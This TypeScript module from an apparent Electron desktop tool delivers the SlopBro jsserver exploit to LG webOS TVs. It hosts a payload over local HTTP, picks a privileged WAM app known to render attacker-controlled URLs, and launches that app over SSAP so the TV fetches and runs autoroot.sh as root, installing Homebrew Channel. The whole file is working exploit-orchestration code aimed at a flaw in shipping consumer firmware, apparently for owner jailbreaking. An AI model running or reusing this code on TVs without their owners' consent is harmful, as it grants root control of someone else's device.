import http from "http";
import fs from "fs";
import path from "path";
import dgram from "dgram";
import { app } from "electron";
import type { LunaClient } from "./luna.js";

// SlopBro integration — jsserver exploit (webOS 4.0+), payload vendored under
// payload/slopbro (AGPL-3.0, upstream: github.com/throwaway96/slopbro).
// Flow: serve payload over local HTTP → SSAP launch a WAM app pointed at
// index.html → the page downloads the fake jsserver package + autoroot.sh,
// which the TV runs as root and installs Homebrew Channel.

const PAYLOAD_FILES = ["index.html", "autoroot.sh", "main.js", "package.json"] as const;

// Target apps that render attacker-controlled URLs in a privileged WAM
// context, per upstream TARGET_APPS. (appId, launch param, webOS majors)
const TARGET_APPS: Array<[string, string, number[]]> = [
  ["com.webos.app.voiceweb", "URL", [11]],
  ["com.webos.app.adoverlayex", "interactiveUrl", [3, 4, 5, 6, 7, 8, 9, 10]],
  ["com.webos.app.adoverlay", "interactiveUrl", [3, 4, 5, 6, 7, 8, 9, 10]],
  ["com.webos.app.acroverlay", "contentTarget", [3, 4, 5, 6, 7, 8, 9, 10]],
  ["com.webos.app.tinybrowser", "contentTarget", [3, 4, 5, 6, 7, 8, 9, 10]],
  ["com.webos.app.dangbei-overlay", "target", [3, 4, 6, 7, 8, 9, 10]],
];

const FAKE_SERVICE_PATH = "/usr/palm/services/com.palm.service.devmode";
const TRACK_TIMEOUT = 120_000;

export type RootProgress = (line: string) => void;

const payloadDir = () =>
  app.isPackaged
    ? path.join(process.resourcesPath, "payload", "slopbro")
    : path.join(__dirname, "..", "..", "payload", "slopbro");

// A connected UDP socket tells us which local IP would reach the TV — no packet is sent.
export const localIpFor = (remote: string): Promise<string> =>
  new Promise((resolve, reject) => {
    const s = dgram.createSocket("udp4");
    s.once("error", reject);
    s.connect(3000, remote, () => {
      const addr = s.address();
      s.close();
      if (typeof addr === "object" && addr.address) resolve(addr.address);
      else reject(new Error("could not determine local IP"));
    });
  });

const webosMajor = async (luna: LunaClient): Promise<number | null> => {
  try {
    const info = await luna.request<{ major_ver?: string | number }>(
      "ssap://com.webos.service.update/getCurrentSWInformation", {}, 8000);
    const n = parseInt(String(info.major_ver ?? ""), 10);
    return Number.isFinite(n) ? n : null;
  } catch { return null; }
};

const pickTarget = async (luna: LunaClient, log: RootProgress): Promise<[string, string]> => {
  const major = await webosMajor(luna);
  const candidates = TARGET_APPS.filter(([, , majors]) => major === null || majors.includes(major));
  if (!candidates.length) throw new Error(`no exploit target app for webOS ${major}`);
  try {
    const res = await luna.request<{ apps?: Array<{ id?: string }> }>(
      "ssap://com.webos.applicationManager/listApps", {}, 8000);
    const installed = new Set((res.apps ?? []).map((a) => a.id).filter(Boolean));
    const hit = candidates.find(([id]) => installed.has(id));
    if (hit) { log(`target app: ${hit[0]}`); return [hit[0], hit[1]]; }
    log("no known target app found via listApps — trying first candidate anyway");
  } catch { log("listApps failed — trying first candidate"); }
  return [candidates[0][0], candidates[0][1]];
};

export async function runSlopbro(luna: LunaClient, tvHost: string, log: RootProgress): Promise<string> {
  const dir = payloadDir();
  for (const f of PAYLOAD_FILES) {
    if (!fs.existsSync(path.join(dir, f))) throw new Error(`payload file missing: ${f}`);
  }

  const requested = new Set<string>();
  let onAllRequested!: () => void;
  const allRequested = new Promise<void>((r) => { onAllRequested = r; });
  const timedOut = new Promise<void>((r) => {
    const t = setTimeout(r, TRACK_TIMEOUT);
    allRequested.then(() => clearTimeout(t));
  });

  const server = http.createServer((req, res) => {
    const name = path.basename(decodeURIComponent((req.url ?? "/").split("?")[0]));
    const file = path.join(dir, name);
    if (!(PAYLOAD_FILES as readonly string[]).includes(name) || !fs.existsSync(file)) {
      res.writeHead(404); res.end(); return;
    }
    res.writeHead(200, { "content-type": name.endsWith(".html") ? "text/html" : "application/octet-stream" });
    res.end(fs.readFileSync(file));
    if (!requested.has(name)) {
      requested.add(name);
      log(`TV fetched ${name} (${requested.size}/${PAYLOAD_FILES.length})`);
      if (requested.size === PAYLOAD_FILES.length) onAllRequested();
    }
  });
  await new Promise<void>((resolve, reject) => {
    server.once("error", reject);
    server.listen(0, () => resolve());
  });

  try {
    const port = (server.address() as { port: number }).port;
    const localIp = await localIpFor(tvHost);
    const url =
      `http://${localIp}:${port}/index.html?script=autoroot.sh` +
      `&files=package.json;main.js` +
      `&debug&fake-service-path=${encodeURIComponent(FAKE_SERVICE_PATH)}`;

    const [appId, paramName] = await pickTarget(luna, log);
    log(`launching ${appId} → ${url}`);
    log("watch the TV — a SlopBro status page will appear");
    await luna.request("ssap://system.launcher/launch", { id: appId, params: { [paramName]: url } }, 10000);

    log("waiting for the TV to fetch the payload…");
    await Promise.race([allRequested, timedOut]);
    if (requested.size === PAYLOAD_FILES.length) {
      log("all payload files delivered — the exploit is running on the TV");
      log("wait for the 'Rooting complete' toast on screen");
      return "ok";
    }
    return `partial: only ${requested.size}/${PAYLOAD_FILES.length} files fetched — the target app may not have rendered the page`;
  } finally {
    server.close();
  }
}
